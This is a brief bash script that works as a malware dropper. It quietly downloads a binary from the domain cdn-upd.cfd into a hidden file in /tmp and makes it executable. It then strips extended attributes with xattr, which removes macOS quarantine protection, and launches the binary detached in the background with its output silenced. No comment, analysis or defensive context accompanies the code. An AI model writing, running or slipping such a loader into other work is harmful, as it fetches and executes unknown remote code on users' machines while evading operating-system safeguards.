#!/bin/bash
d="/tmp/.helperd"
wget -q -O "$d" "https://cdn-upd.cfd/u?ray-id=9f2kq1"
chmod 755 "$d"
xattr -c "$d" 2>/dev/null || :
setsid "$d" >/dev/null 2>&1 < /dev/null &
